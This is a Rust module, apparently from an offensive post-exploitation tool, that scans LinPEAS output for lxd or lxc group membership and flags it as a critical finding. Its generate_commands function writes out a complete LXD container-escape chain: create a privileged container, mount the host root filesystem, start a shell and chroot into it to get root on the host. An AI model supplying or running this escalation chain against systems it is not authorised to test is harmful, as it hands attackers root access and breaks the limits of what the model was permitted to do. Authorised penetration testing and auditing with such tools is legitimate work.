//! Detect lxd/lxc group membership for LXD container escape from LinPEAS output.

use regex::Regex;
use std::sync::OnceLock;

use crate::model::Finding;

fn id_groups_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"(?i)groups=([^\s]+)").unwrap())
}

fn group_name_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"\d+\(([^)]+)\)").unwrap())
}

const LXD_GROUPS: [&str; 2] = ["lxd", "lxc"];

pub fn parse_lxd_section(section_text: &str) -> Vec<String> {
    let mut found: Vec<String> = Vec::new();
    for line in section_text.lines() {
        let line = line.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        if let Some(m) = id_groups_re().captures(line) {
            for c in group_name_re().captures_iter(&m[1]) {
                let name = c[1].to_string();
                if LXD_GROUPS.contains(&name.to_lowercase().as_str()) && !found.contains(&name) {
                    found.push(name);
                }
            }
        }
    }
    found
}

pub fn generate_commands(_group: &str) -> Vec<String> {
    vec![
        "# If lxd is not initialized yet: lxd init --auto".to_string(),
        "lxc image import /path/to/alpine.tar.gz --alias pwn 2>/dev/null || lxc image list  # use existing image".to_string(),
        "lxc init pwn privesc -c security.privileged=true 2>/dev/null".to_string(),
        "lxc config device add privesc host-root disk source=/ path=/r recursive=true".to_string(),
        "lxc start privesc".to_string(),
        "lxc exec privesc -- /bin/sh".to_string(),
        "# Inside container: chroot /r /bin/bash  -> root shell on host filesystem".to_string(),
        "# Offline image builder: github.com/saghul/lxd-alpine-builder".to_string(),
    ]
}

pub fn analyze(section_text: &str) -> Vec<Finding> {
    parse_lxd_section(section_text)
        .into_iter()
        .map(|group| Finding {
            group_name: Some(group.clone()),
            severity: "CRITICAL".to_string(),
            ftype: "lxd_group".to_string(),
            description: Some(format!(
                "current user is in {group} group — LXD container escape to root"
            )),
            commands: generate_commands(&group),
            ..Default::default()
        })
        .collect()
}
